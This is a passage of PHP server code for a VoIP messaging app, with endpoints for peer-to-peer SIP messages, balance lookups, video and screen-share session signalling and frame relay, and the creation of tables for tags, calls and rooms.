                if ((int)($ma['last_seen_at'] ?? 0) >= $onlineCutoff) {
                    $recipientOnline = true;
                }
            }
        }
    } catch (Throwable $ignored) {}

    if (!$recipientFound) {
        json_response([
            'ok' => false,
            'code' => 'not_app_user',
            'recipient_in_app' => false,
            'error' => 'এই SIP ID এখনো Salam Caller অ্যাপে রেজিস্টার্ড নয়। Free P2P মেসেজ শুধু Salam Caller অ্যাপ ইউজারদের মধ্যেই কাজ করে।',
        ], 200);
    }

    $ins = $pdo->prepare('INSERT INTO sip_p2p_messages (sender_sip, sender_display, sender_device_id, recipient_sip, message_text, is_delivered, delivered_at, created_at) VALUES (?, ?, ?, ?, ?, 0, 0, ?)');
    $ins->execute([$senderSip, $senderDisp !== '' ? $senderDisp : $senderSip, $deviceId, $recSip, $msgText, $now]);
    $newId = (int)$pdo->lastInsertId();

    json_response([
        'ok' => true,
        'id' => $newId,
        'recipient_sip' => $recSip,
        'recipient_user' => $recUserOnly,
        'recipient_in_app' => true,
        'recipient_online' => $recipientOnline,
        'created_at' => $now,
    ]);
}

if ($action === 'fetch_sip_p2p') {
    $sipCandidates = resolve_device_sip_handles($pdo, $deviceId, $input);
    $messages = [];
    if (!empty($sipCandidates)) {
        $ph = implode(',', array_fill(0, count($sipCandidates), '?'));
        $stmtP2p = $pdo->prepare("SELECT * FROM sip_p2p_messages WHERE is_delivered = 0 AND sender_device_id <> ? AND lower(recipient_sip) IN ({$ph}) ORDER BY id ASC LIMIT 50");
        $stmtP2p->execute(array_merge([$deviceId], $sipCandidates));
        $rows = $stmtP2p->fetchAll();
        if (!empty($rows)) {
            $ids = [];
            foreach ($rows as $row) {
                $ids[] = (int)$row['id'];
                $messages[] = [
                    'id' => (int)$row['id'],
                    'sender_sip' => (string)$row['sender_sip'],
                    'sender_display' => (string)$row['sender_display'],
                    'recipient_sip' => (string)$row['recipient_sip'],
                    'message_text' => (string)$row['message_text'],
                    'created_at' => (int)$row['created_at'],
                ];
            }
            $dPh = implode(',', array_fill(0, count($ids), '?'));
            $pdo->prepare("UPDATE sip_p2p_messages SET is_delivered = 1, delivered_at = ? WHERE id IN ({$dPh})")
                ->execute(array_merge([$now], $ids));
        }
    }
    json_response([
        'ok' => true,
        'messages' => $messages,
    ]);
}

if ($action === 'app_sip_balance') {
    // Internal Salam Caller in-app balance relay (independent of external Balance API key/limit lock).
    // Strictly requires a registered, non-blocked device_id and enforces per-device + per-IP rate limits.
    $devStmt = $pdo->prepare('SELECT device_id, is_blocked, sip_balance, sip_username, sip_server FROM devices WHERE device_id = ? LIMIT 1');
    $devStmt->execute([$deviceId]);
    $devRow = $devStmt->fetch();
    if (!$devRow) {
        json_response(['ok' => false, 'error' => 'Unregistered device'], 403);
    }
    if ((int)($devRow['is_blocked'] ?? 0) === 1) {
        json_response(['ok' => false, 'error' => 'Device blocked'], 403);
    }

    $rawDomain = trim((string)($input['sip_domain'] ?? ''));
    $sipUser = trim((string)($input['sip_user'] ?? ''));
    $sipPass = (string)($input['sip_pass'] ?? '');
    $sipPort = (int)($input['sip_port'] ?? 5060);
    if ($sipPort < 1 || $sipPort > 65535) {
        $sipPort = 5060;
    }
    if (
        $rawDomain === '' || strlen($rawDomain) > 190 ||
        $sipUser === '' || strlen($sipUser) > 120 ||
        $sipPass === '' || strlen($sipPass) > 180
    ) {
        json_response(['ok' => false, 'error' => 'Missing SIP parameters'], 400);
    }

    // Per-device and per-IP sliding-window rate limits + 3s dedup cooldown
    $clientIp = resolve_client_ip();
    try {
        $pdo->exec("
            CREATE TABLE IF NOT EXISTS app_balance_rate_limits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT NOT NULL,
                ip_addr TEXT NOT NULL DEFAULT '',
                fp TEXT NOT NULL DEFAULT '',
                created_at INTEGER NOT NULL
            )
        ");
        $pdo->exec('CREATE INDEX IF NOT EXISTS idx_abrl_dev_time ON app_balance_rate_limits(device_id, created_at)');
        $pdo->exec('CREATE INDEX IF NOT EXISTS idx_abrl_ip_time ON app_balance_rate_limits(ip_addr, created_at)');

        $hourCutoff = $now - 3600;
        $pdo->prepare('DELETE FROM app_balance_rate_limits WHERE created_at < ?')->execute([$now - 7200]);

        $devCountStmt = $pdo->prepare('SELECT COUNT(*) FROM app_balance_rate_limits WHERE device_id = ? AND created_at >= ?');
        $devCountStmt->execute([$deviceId, $hourCutoff]);
        if ((int)$devCountStmt->fetchColumn() >= 60) {
            json_response(['ok' => false, 'error' => 'Rate limit reached'], 429);
        }

        if ($clientIp !== '') {
            $ipCountStmt = $pdo->prepare('SELECT COUNT(*) FROM app_balance_rate_limits WHERE ip_addr = ? AND created_at >= ?');
            $ipCountStmt->execute([$clientIp, $hourCutoff]);
            if ((int)$ipCountStmt->fetchColumn() >= 120) {
                json_response(['ok' => false, 'error' => 'Rate limit reached'], 429);
            }
        }

        $fp = hash('sha256', strtolower($deviceId . '|' . $rawDomain . '|' . $sipUser . '|' . $sipPort));
        $recentStmt = $pdo->prepare('SELECT created_at FROM app_balance_rate_limits WHERE fp = ? AND created_at >= ? ORDER BY id DESC LIMIT 1');
        $recentStmt->execute([$fp, $now - 3]);
        if ($recentStmt->fetch()) {
            $cachedBalText = trim((string)($devRow['sip_balance'] ?? ''));
            if (
                $cachedBalText !== '' &&
                $cachedBalText !== '—' &&
                strtolower(trim((string)($devRow['sip_username'] ?? ''))) === strtolower($sipUser) &&
                strtolower(trim((string)($devRow['sip_server'] ?? ''))) === strtolower($rawDomain)
            ) {
                json_response([
                    'ok'           => true,
                    'balance'      => $cachedBalText,
                    'currency'     => '',
                    'balance_text' => $cachedBalText,
                    'cached'       => true,
                    'checked_at'   => date('Y-m-d H:i:s', $now),
                ]);
            }
        }

        $pdo->prepare('INSERT INTO app_balance_rate_limits (device_id, ip_addr, fp, created_at) VALUES (?, ?, ?, ?)')
            ->execute([$deviceId, $clientIp, $fp, $now]);
    } catch (Throwable $ignored) {}

    // Locate sibling sip_api/api.php safely from fixed server directories only
    $docRoot = rtrim((string)($_SERVER['DOCUMENT_ROOT'] ?? ''), '/\\');
    $candidates = [
        dirname(__DIR__) . DIRECTORY_SEPARATOR . 'sip_api' . DIRECTORY_SEPARATOR . 'api.php',
    ];
    if ($docRoot !== '') {
        $candidates[] = $docRoot . DIRECTORY_SEPARATOR . 'sip_api' . DIRECTORY_SEPARATOR . 'api.php';
    }
    $sipApiPath = '';
    foreach ($candidates as $cand) {
        $resolved = realpath($cand);
        if ($resolved !== false && is_file($resolved) && is_readable($resolved)) {
            $sipApiPath = $resolved;
            break;
        }
    }
    if ($sipApiPath === '') {
        json_response(['ok' => false, 'error' => 'Balance resolver unavailable'], 200);
    }

    @set_time_limit(28);
    if (!defined('SALAM_SIP_API_LIB_ONLY')) {
        define('SALAM_SIP_API_LIB_ONLY', true);
    }
    require_once $sipApiPath;

    if (!function_exists('sanitize_public_host') || !function_exists('fetch_live_sip_balance')) {
        json_response(['ok' => false, 'error' => 'Balance resolver unavailable'], 200);
    }

    $safeDomain = sanitize_public_host($rawDomain);
    if ($safeDomain === '') {
        json_response(['ok' => false, 'error' => 'Invalid SIP server host'], 400);
    }

    try {
        $res = fetch_live_sip_balance($safeDomain, $sipUser, $sipPort, $sipPass);
    } catch (Throwable $e) {
        json_response(['ok' => false, 'error' => 'Unable to fetch SIP balance'], 200);
    }

    $bal = trim((string)($res['balance'] ?? ''));
    $cur = trim((string)($res['currency'] ?? ''));
    $balText = trim((string)($res['balance_text'] ?? ''));
    if ($balText === '' && $bal !== '') {
        $balText = ($cur !== '' && stripos($bal, $cur) === false) ? trim($bal . ' ' . $cur) : $bal;
    }

    if (!empty($res['ok']) && $bal !== '') {
        try {
            $pdo->prepare('UPDATE devices SET sip_balance = ?, last_seen_at = ? WHERE device_id = ?')
                ->execute([$balText, $now, $deviceId]);
        } catch (Throwable $ignored) {}

        json_response([
            'ok'           => true,
            'balance'      => $bal,
            'currency'     => $cur,
            'balance_text' => $balText,
            'checked_at'   => date('Y-m-d H:i:s', $now),
        ]);
    }

    json_response([
        'ok'         => false,
        'error'      => 'Balance not exposed by SIP server',
        'checked_at' => date('Y-m-d H:i:s', $now),
    ], 200);
}

if (in_array($action, ['media_session_invite', 'media_session_poll', 'media_session_respond', 'media_frame_push', 'media_frame_pull'], true)) {
    // App-to-app live SIP Video Call & Screen Share signaling + single-slot latest-frame relay.
    // Strictly requires a registered, non-blocked device_id and session participant authorization.
    $devStmt = $pdo->prepare('SELECT device_id, is_blocked, sip_username, sip_server FROM devices WHERE device_id = ? LIMIT 1');
    $devStmt->execute([$deviceId]);
    $devRow = $devStmt->fetch();
    if (!$devRow) {
        json_response(['ok' => false, 'error' => 'Unregistered device'], 403);
    }
    if ((int)($devRow['is_blocked'] ?? 0) === 1) {
        json_response(['ok' => false, 'error' => 'Device blocked'], 403);
    }

    $pdo->exec("
        CREATE TABLE IF NOT EXISTS app_media_sessions (
            session_id TEXT PRIMARY KEY,
            caller_device_id TEXT NOT NULL,
            caller_sip TEXT NOT NULL,
            caller_display TEXT NOT NULL DEFAULT '',
            callee_sip TEXT NOT NULL,
            callee_user TEXT NOT NULL DEFAULT '',
            callee_device_id TEXT NOT NULL DEFAULT '',
            initial_mode TEXT NOT NULL DEFAULT 'video',
            caller_mode TEXT NOT NULL DEFAULT 'video',
            callee_mode TEXT NOT NULL DEFAULT 'off',
            status TEXT NOT NULL DEFAULT 'ringing',
            created_at INTEGER NOT NULL,
            updated_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS app_media_latest_frames (
            session_id TEXT NOT NULL,
            sender_device_id TEXT NOT NULL,
            kind TEXT NOT NULL DEFAULT 'video',
            seq INTEGER NOT NULL DEFAULT 0,
            width INTEGER NOT NULL DEFAULT 0,
            height INTEGER NOT NULL DEFAULT 0,
            frame_b64 TEXT NOT NULL,
            updated_at INTEGER NOT NULL,
            PRIMARY KEY (session_id, sender_device_id)
        )
    ");
    $pdo->exec('CREATE INDEX IF NOT EXISTS idx_ams_callee ON app_media_sessions(callee_user, status, updated_at)');

    // Lightweight automatic cleanup so SQLite stays tiny and fast
    if (($now % 5) === 0 || $action === 'media_session_invite') {
        $pdo->prepare("UPDATE app_media_sessions SET status = 'ended', updated_at = ? WHERE status = 'ringing' AND created_at < ?")
            ->execute([$now, $now - 60]);
        $pdo->prepare("UPDATE app_media_sessions SET status = 'ended', updated_at = ? WHERE status = 'accepted' AND updated_at < ?")
            ->execute([$now, $now - 180]);
        $pdo->prepare('DELETE FROM app_media_latest_frames WHERE updated_at < ?')->execute([$now - 120]);
        $pdo->prepare('DELETE FROM app_media_sessions WHERE updated_at < ?')->execute([$now - 900]);
    }

    $normalizeMode = static function (string $m, string $fallback = 'off'): string {
        $x = strtolower(trim($m));
        return in_array($x, ['video', 'screen', 'off'], true) ? $x : $fallback;
    };

    if ($action === 'media_session_invite') {
        $callerSip = substr(trim((string)($input['sender_sip'] ?? $devRow['sip_username'] ?? '')), 0, 140);
        $callerDisp = substr(trim((string)($input['sender_display'] ?? $callerSip)), 0, 80);
        $rawTarget = strtolower(substr(trim((string)($input['recipient_sip'] ?? $input['target_sip'] ?? '')), 0, 140));
        $rawTarget = trim((string)preg_replace('/^sips?:/i', '', $rawTarget));
        $mode = $normalizeMode((string)($input['mode'] ?? 'video'), 'video');
        if ($mode === 'off') $mode = 'video';

        if ($callerSip === '' || $rawTarget === '') {
            json_response(['ok' => false, 'code' => 'missing_fields', 'error' => 'SIP account and target SIP ID are required'], 400);
        }

        $targetUser = strpos($rawTarget, '@') !== false ? trim(explode('@', $rawTarget, 2)[0]) : $rawTarget;
        $targetDigits = preg_replace('/[^0-9a-zA-Z._-]/', '', $targetUser) ?? $targetUser;

        // Verify recipient uses Salam Caller app
        $foundDevId = '';
        $recipientFound = false;
        $recipientOnline = false;
        $onlineCutoff = $now - ONLINE_TIMEOUT_SECONDS;

        $dc = $pdo->prepare("
            SELECT device_id, last_seen_at
            FROM devices
            WHERE is_blocked = 0 AND device_id <> ? AND (
                lower(trim(sip_username)) = ?
                OR lower(trim(sip_username)) = ?
                OR lower(trim(sip_username)) LIKE ?
                OR (sip_server <> '' AND lower(trim(sip_username) || '@' || trim(sip_server)) = ?)
            )
            ORDER BY last_seen_at DESC
            LIMIT 1
        ");
        $dc->execute([$deviceId, $rawTarget, $targetUser, $targetUser . '@%', $rawTarget]);
        $mDev = $dc->fetch();
        if ($mDev) {
            $recipientFound = true;
            $foundDevId = (string)$mDev['device_id'];
            if ((int)($mDev['last_seen_at'] ?? 0) >= $onlineCutoff) {
                $recipientOnline = true;
            }
        } else {
            $ac = $pdo->prepare("
                SELECT a.device_id, d.last_seen_at
                FROM device_sip_accounts a
                LEFT JOIN devices d ON d.device_id = a.device_id
                WHERE a.device_id <> ? AND COALESCE(d.is_blocked, 0) = 0 AND (
                    lower(trim(a.username)) = ?
                    OR lower(trim(a.username)) = ?
                    OR lower(trim(a.username)) = ?
                    OR (a.domain <> '' AND lower(trim(a.username) || '@' || trim(a.domain)) = ?)
                )
                ORDER BY COALESCE(d.last_seen_at, a.updated_at) DESC
                LIMIT 1
            ");
            $ac->execute([$deviceId, $rawTarget, $targetUser, $targetDigits, $rawTarget]);
            $mAcc = $ac->fetch();
            if ($mAcc) {
                $recipientFound = true;
                $foundDevId = (string)$mAcc['device_id'];
                if ((int)($mAcc['last_seen_at'] ?? 0) >= $onlineCutoff) {
                    $recipientOnline = true;
                }
            }
        }

        if (!$recipientFound) {
            json_response([
                'ok' => false,
                'code' => 'not_app_user',
                'error' => 'Ei SIP user ekhono Salam Caller app-e registered noy. Video call & Screen share shudhu app-to-app kaj kore.',
            ], 200);
        }

        // Rate-limit invite creation per device (max 30 per 10 mins)
        $invCnt = $pdo->prepare('SELECT COUNT(*) FROM app_media_sessions WHERE caller_device_id = ? AND created_at >= ?');
        $invCnt->execute([$deviceId, $now - 600]);
        if ((int)$invCnt->fetchColumn() >= 30) {
            json_response(['ok' => false, 'error' => 'Too many invitations. Try again shortly.'], 429);
        }

        // Close prior ringing/active sessions initiated by this caller
        $pdo->prepare("UPDATE app_media_sessions SET status = 'ended', updated_at = ? WHERE caller_device_id = ? AND status IN ('ringing', 'accepted')")
            ->execute([$now, $deviceId]);

        $sessionId = bin2hex(random_bytes(12));
        $ins = $pdo->prepare("
            INSERT INTO app_media_sessions
                (session_id, caller_device_id, caller_sip, caller_display, callee_sip, callee_user, callee_device_id, initial_mode, caller_mode, callee_mode, status, created_at, updated_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 'off', 'ringing', ?, ?)
        ");
        $ins->execute([
            $sessionId,
            $deviceId,
            $callerSip,
            $callerDisp !== '' ? $callerDisp : $callerSip,
            $rawTarget,
            $targetUser,
            $foundDevId,
            $mode,
            $mode,
            $now,
            $now,
        ]);

        json_response([
            'ok' => true,
            'session_id' => $sessionId,
            'mode' => $mode,
            'callee_sip' => $rawTarget,
            'callee_online' => $recipientOnline,
            'status' => 'ringing',
        ]);
    }

    if ($action === 'media_session_poll') {
        $handles = resolve_device_sip_handles($pdo, $deviceId, $input);
        $incoming = null;

        if (!empty($handles)) {
            $ph = implode(',', array_fill(0, count($handles), '?'));
            $stmtIn = $pdo->prepare("
                SELECT session_id, caller_sip, caller_display, callee_sip, initial_mode, caller_mode, status, created_at
                FROM app_media_sessions
                WHERE status = 'ringing'
                  AND caller_device_id <> ?
                  AND created_at >= ?
                  AND (
                      callee_device_id = ?
                      OR lower(callee_sip) IN ({$ph})
                      OR lower(callee_user) IN ({$ph})
                  )
                ORDER BY created_at DESC
                LIMIT 1
            ");
            $stmtIn->execute(array_merge([$deviceId, $now - 50, $deviceId], $handles, $handles));
            $rowIn = $stmtIn->fetch();
            if ($rowIn) {
                $incoming = [
                    'session_id' => (string)$rowIn['session_id'],
                    'caller_sip' => (string)$rowIn['caller_sip'],
                    'caller_display' => (string)$rowIn['caller_display'],
                    'mode' => (string)$rowIn['initial_mode'],
                    'created_at' => (int)$rowIn['created_at'],
                ];
            }
        } else {
            $stmtIn = $pdo->prepare("
                SELECT session_id, caller_sip, caller_display, callee_sip, initial_mode, caller_mode, status, created_at
                FROM app_media_sessions
                WHERE status = 'ringing' AND caller_device_id <> ? AND callee_device_id = ? AND created_at >= ?
                ORDER BY created_at DESC LIMIT 1
            ");
            $stmtIn->execute([$deviceId, $deviceId, $now - 50]);
            $rowIn = $stmtIn->fetch();
            if ($rowIn) {
                $incoming = [
                    'session_id' => (string)$rowIn['session_id'],
                    'caller_sip' => (string)$rowIn['caller_sip'],
                    'caller_display' => (string)$rowIn['caller_display'],
                    'mode' => (string)$rowIn['initial_mode'],
                    'created_at' => (int)$rowIn['created_at'],
                ];
            }
        }

        $activeState = null;
        $reqSid = preg_replace('/[^a-f0-9]/i', '', (string)($input['session_id'] ?? ''));
        if ($reqSid !== '' && strlen($reqSid) <= 40) {
            $sStmt = $pdo->prepare('SELECT * FROM app_media_sessions WHERE session_id = ? LIMIT 1');
            $sStmt->execute([$reqSid]);
            $sRow = $sStmt->fetch();
            if ($sRow && ((string)$sRow['caller_device_id'] === $deviceId || (string)$sRow['callee_device_id'] === $deviceId)) {
                $isCaller = ((string)$sRow['caller_device_id'] === $deviceId);
                $activeState = [
                    'session_id' => (string)$sRow['session_id'],
                    'status' => (string)$sRow['status'],
                    'peer_mode' => $isCaller ? (string)$sRow['callee_mode'] : (string)$sRow['caller_mode'],
                    'my_mode' => $isCaller ? (string)$sRow['caller_mode'] : (string)$sRow['callee_mode'],
                    'updated_at' => (int)$sRow['updated_at'],
                ];
            }
        }

        json_response([
            'ok' => true,
            'incoming' => $incoming,
            'session' => $activeState,
        ]);
    }

    if ($action === 'media_session_respond') {
        $sid = preg_replace('/[^a-f0-9]/i', '', (string)($input['session_id'] ?? ''));
        $decision = strtolower(trim((string)($input['decision'] ?? '')));
        if ($sid === '' || !in_array($decision, ['accept', 'reject', 'end', 'set_mode'], true)) {
            json_response(['ok' => false, 'error' => 'Invalid session response parameters'], 400);
        }

        $sStmt = $pdo->prepare('SELECT * FROM app_media_sessions WHERE session_id = ? LIMIT 1');
        $sStmt->execute([$sid]);
        $sRow = $sStmt->fetch();
        if (!$sRow) {
            json_response(['ok' => false, 'error' => 'Session not found'], 404);
        }

        $isCaller = ((string)$sRow['caller_device_id'] === $deviceId);
        $isCallee = ((string)$sRow['callee_device_id'] === $deviceId);
        if (!$isCaller && !$isCallee) {
            $handles = resolve_device_sip_handles($pdo, $deviceId, $input);
            if (in_array(strtolower((string)$sRow['callee_sip']), $handles, true)
                || in_array(strtolower((string)$sRow['callee_user']), $handles, true)) {
                $isCallee = true;
            }
        }
        if (!$isCaller && !$isCallee) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }

        if ($decision === 'accept') {
            $myMode = $normalizeMode((string)($input['mode'] ?? 'video'), 'video');
            $pdo->prepare("UPDATE app_media_sessions SET status = 'accepted', callee_device_id = ?, callee_mode = ?, updated_at = ? WHERE session_id = ?")
                ->execute([$deviceId, $myMode, $now, $sid]);
            json_response(['ok' => true, 'session_id' => $sid, 'status' => 'accepted', 'my_mode' => $myMode]);
        }

        if ($decision === 'reject') {
            $pdo->prepare("UPDATE app_media_sessions SET status = 'rejected', updated_at = ? WHERE session_id = ?")
                ->execute([$now, $sid]);
            $pdo->prepare('DELETE FROM app_media_latest_frames WHERE session_id = ?')->execute([$sid]);
            json_response(['ok' => true, 'session_id' => $sid, 'status' => 'rejected']);
        }

        if ($decision === 'end') {
            $pdo->prepare("UPDATE app_media_sessions SET status = 'ended', updated_at = ? WHERE session_id = ?")
                ->execute([$now, $sid]);
            $pdo->prepare('DELETE FROM app_media_latest_frames WHERE session_id = ?')->execute([$sid]);
            json_response(['ok' => true, 'session_id' => $sid, 'status' => 'ended']);
        }

        // set_mode
        $newMode = $normalizeMode((string)($input['mode'] ?? 'off'), 'off');
        if ($isCaller) {
            $pdo->prepare('UPDATE app_media_sessions SET caller_mode = ?, updated_at = ? WHERE session_id = ?')
                ->execute([$newMode, $now, $sid]);
        } else {
            $pdo->prepare('UPDATE app_media_sessions SET callee_mode = ?, updated_at = ? WHERE session_id = ?')
                ->execute([$newMode, $now, $sid]);
        }
        if ($newMode === 'off') {
            $pdo->prepare('DELETE FROM app_media_latest_frames WHERE session_id = ? AND sender_device_id = ?')
                ->execute([$sid, $deviceId]);
        }
        json_response(['ok' => true, 'session_id' => $sid, 'mode' => $newMode]);
    }

    if ($action === 'media_frame_push') {
        $sid = preg_replace('/[^a-f0-9]/i', '', (string)($input['session_id'] ?? ''));
        $kind = $normalizeMode((string)($input['kind'] ?? 'video'), 'video');
        $seq = max(1, (int)($input['seq'] ?? 1));
        $w = max(0, min(1920, (int)($input['width'] ?? 0)));
        $h = max(0, min(1920, (int)($input['height'] ?? 0)));
        $frameB64 = trim((string)($input['frame_b64'] ?? ''));

        if ($sid === '' || $frameB64 === '' || strlen($frameB64) > 220000) {
            json_response(['ok' => false, 'error' => 'Invalid or oversized frame'], 400);
        }
        // Only accept valid base64-encoded JPEG frames (header FF D8 FF -> /9j/)
        if (strpos($frameB64, '/9j/') !== 0 || !preg_match('/^[A-Za-z0-9+\/=]+$/', $frameB64)) {
            json_response(['ok' => false, 'error' => 'Invalid JPEG frame encoding'], 400);
        }

        $sStmt = $pdo->prepare('SELECT caller_device_id, callee_device_id, status FROM app_media_sessions WHERE session_id = ? LIMIT 1');
        $sStmt->execute([$sid]);
        $sRow = $sStmt->fetch();
        if (!$sRow) {
            json_response(['ok' => false, 'status' => 'ended', 'error' => 'Session ended'], 200);
        }
        $isCaller = ((string)$sRow['caller_device_id'] === $deviceId);
        $isCallee = ((string)$sRow['callee_device_id'] === $deviceId);
        if (!$isCaller && !$isCallee) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }
        $status = (string)$sRow['status'];
        if ($status === 'ended' || $status === 'rejected') {
            json_response(['ok' => false, 'status' => $status], 200);
        }

        $pdo->prepare("
            INSERT OR REPLACE INTO app_media_latest_frames
                (session_id, sender_device_id, kind, seq, width, height, frame_b64, updated_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ")->execute([$sid, $deviceId, $kind, $seq, $w, $h, $frameB64, $now]);

        $col = $isCaller ? 'caller_mode' : 'callee_mode';
        $pdo->prepare("UPDATE app_media_sessions SET {$col} = ?, updated_at = ? WHERE session_id = ?")
            ->execute([$kind, $now, $sid]);

        json_response(['ok' => true, 'status' => $status, 'seq' => $seq]);
    }

    if ($action === 'media_frame_pull') {
        $sid = preg_replace('/[^a-f0-9]/i', '', (string)($input['session_id'] ?? ''));
        $sinceSeq = max(0, (int)($input['since_seq'] ?? 0));
        if ($sid === '') {
            json_response(['ok' => false, 'error' => 'session_id required'], 400);
        }

        $sStmt = $pdo->prepare('SELECT caller_device_id, callee_device_id, caller_mode, callee_mode, status FROM app_media_sessions WHERE session_id = ? LIMIT 1');
        $sStmt->execute([$sid]);
        $sRow = $sStmt->fetch();
        if (!$sRow) {
            json_response(['ok' => true, 'status' => 'ended', 'peer_mode' => 'off', 'has_frame' => false]);
        }
        $isCaller = ((string)$sRow['caller_device_id'] === $deviceId);
        $isCallee = ((string)$sRow['callee_device_id'] === $deviceId);
        if (!$isCaller && !$isCallee) {
            json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        }

        $status = (string)$sRow['status'];
        $peerMode = $isCaller ? (string)$sRow['callee_mode'] : (string)$sRow['caller_mode'];

        if ($status !== 'accepted') {
            json_response([
                'ok' => true,
                'status' => $status,
                'peer_mode' => $peerMode,
                'has_frame' => false,
            ]);
        }

        $fStmt = $pdo->prepare('SELECT kind, seq, width, height, frame_b64, updated_at FROM app_media_latest_frames WHERE session_id = ? AND sender_device_id <> ? LIMIT 1');
        $fStmt->execute([$sid, $deviceId]);
        $fRow = $fStmt->fetch();
        if ($fRow && (int)$fRow['seq'] > $sinceSeq) {
            json_response([
                'ok' => true,
                'status' => $status,
                'peer_mode' => $peerMode,
                'has_frame' => true,
                'kind' => (string)$fRow['kind'],
                'seq' => (int)$fRow['seq'],
                'width' => (int)$fRow['width'],
                'height' => (int)$fRow['height'],
                'frame_b64' => (string)$fRow['frame_b64'],
                'updated_at' => (int)$fRow['updated_at'],
            ]);
        }

        json_response([
            'ok' => true,
            'status' => $status,
            'peer_mode' => $peerMode,
            'has_frame' => false,
        ]);
    }
}

$tagActions = [
    'tag_profile_set', 'tag_profile_get', 'tag_directory_search', 'tag_resolve',
    'tag_call_invite', 'tag_call_poll', 'tag_call_respond', 'tag_audio_push', 'tag_audio_pull',
    'room_create', 'room_join', 'room_poll', 'room_chat_send', 'room_audio_push', 'room_audio_pull', 'room_leave', 'room_burn',
    'incall_chat_send', 'incall_chat_poll',
    'voice_note_send', 'voice_note_list', 'voice_note_get', 'voice_note_delete',
    'tag_block_set', 'tag_block_list', 'tag_report_user',
];

if (in_array($action, $tagActions, true)) {
    try {
    $devStmt = $pdo->prepare('SELECT device_id, is_blocked, sip_username FROM devices WHERE device_id = ? LIMIT 1');
    $devStmt->execute([$deviceId]);
    $devRow = $devStmt->fetch();
    if (!$devRow) {
        $devRow = upsert_device($pdo, $deviceId, $input, $now, $action);
    } else {
        $pdo->prepare('UPDATE devices SET last_seen_at = ? WHERE device_id = ?')->execute([$now, $deviceId]);
    }
    if ((int)($devRow['is_blocked'] ?? 0) === 1) {
        json_response(['ok' => false, 'error' => 'Device blocked'], 403);
    }

    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_profiles (
            device_id TEXT PRIMARY KEY,
            tag_handle TEXT NOT NULL UNIQUE COLLATE NOCASE,
            display_name TEXT NOT NULL DEFAULT '',
            bio TEXT NOT NULL DEFAULT '',
            hide_from_directory INTEGER NOT NULL DEFAULT 0,
            low_data_pref INTEGER NOT NULL DEFAULT 0,
            created_at INTEGER NOT NULL,
            updated_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_blocks (
            blocker_device_id TEXT NOT NULL,
            blocked_tag TEXT NOT NULL COLLATE NOCASE,
            blocked_device_id TEXT NOT NULL DEFAULT '',
            created_at INTEGER NOT NULL,
            PRIMARY KEY (blocker_device_id, blocked_tag)
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_reports (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            reporter_device_id TEXT NOT NULL,
            reporter_tag TEXT NOT NULL DEFAULT '',
            target_tag TEXT NOT NULL,
            target_device_id TEXT NOT NULL DEFAULT '',
            reason TEXT NOT NULL,
            details TEXT NOT NULL DEFAULT '',
            created_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_voice_calls (
            call_id TEXT PRIMARY KEY,
            caller_device_id TEXT NOT NULL,
            caller_tag TEXT NOT NULL,
            caller_display TEXT NOT NULL DEFAULT '',
            callee_device_id TEXT NOT NULL,
            callee_tag TEXT NOT NULL,
            low_data INTEGER NOT NULL DEFAULT 0,
            status TEXT NOT NULL DEFAULT 'ringing',
            created_at INTEGER NOT NULL,
            updated_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_call_audio (
            call_id TEXT NOT NULL,
            sender_device_id TEXT NOT NULL,
            seq INTEGER NOT NULL,
            sample_rate INTEGER NOT NULL DEFAULT 8000,
            codec TEXT NOT NULL DEFAULT 'pcmu',
            audio_b64 TEXT NOT NULL,
            created_at INTEGER NOT NULL,
            PRIMARY KEY (call_id, sender_device_id, seq)
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS incall_chat_messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            channel_key TEXT NOT NULL,
            sender_device_id TEXT NOT NULL,
            sender_label TEXT NOT NULL,
            body TEXT NOT NULL,
            created_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_rooms (
            room_code TEXT PRIMARY KEY,
            title TEXT NOT NULL,
            host_device_id TEXT NOT NULL,
            host_tag TEXT NOT NULL,
            is_burnable INTEGER NOT NULL DEFAULT 0,
            pin_hash TEXT NOT NULL DEFAULT '',
            max_members INTEGER NOT NULL DEFAULT 8,
            status TEXT NOT NULL DEFAULT 'active',
            created_at INTEGER NOT NULL,
            updated_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_room_members (
            room_code TEXT NOT NULL,
            device_id TEXT NOT NULL,
            tag_handle TEXT NOT NULL,
            display_name TEXT NOT NULL DEFAULT '',
            is_muted INTEGER NOT NULL DEFAULT 0,
            is_speaking INTEGER NOT NULL DEFAULT 0,
            last_seen_at INTEGER NOT NULL,
            PRIMARY KEY (room_code, device_id)
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_room_messages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            room_code TEXT NOT NULL,
            sender_device_id TEXT NOT NULL,
            sender_label TEXT NOT NULL,
            body TEXT NOT NULL,
            created_at INTEGER NOT NULL
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_room_audio (
            room_code TEXT NOT NULL,
            sender_device_id TEXT NOT NULL,
            sender_tag TEXT NOT NULL DEFAULT '',
            seq INTEGER NOT NULL,
            sample_rate INTEGER NOT NULL DEFAULT 8000,
            codec TEXT NOT NULL DEFAULT 'pcmu',
            audio_b64 TEXT NOT NULL,
            created_at INTEGER NOT NULL,
            PRIMARY KEY (room_code, sender_device_id, seq)
        )
    ");
    $pdo->exec("
        CREATE TABLE IF NOT EXISTS tag_voice_notes (
            note_id TEXT PRIMARY KEY,
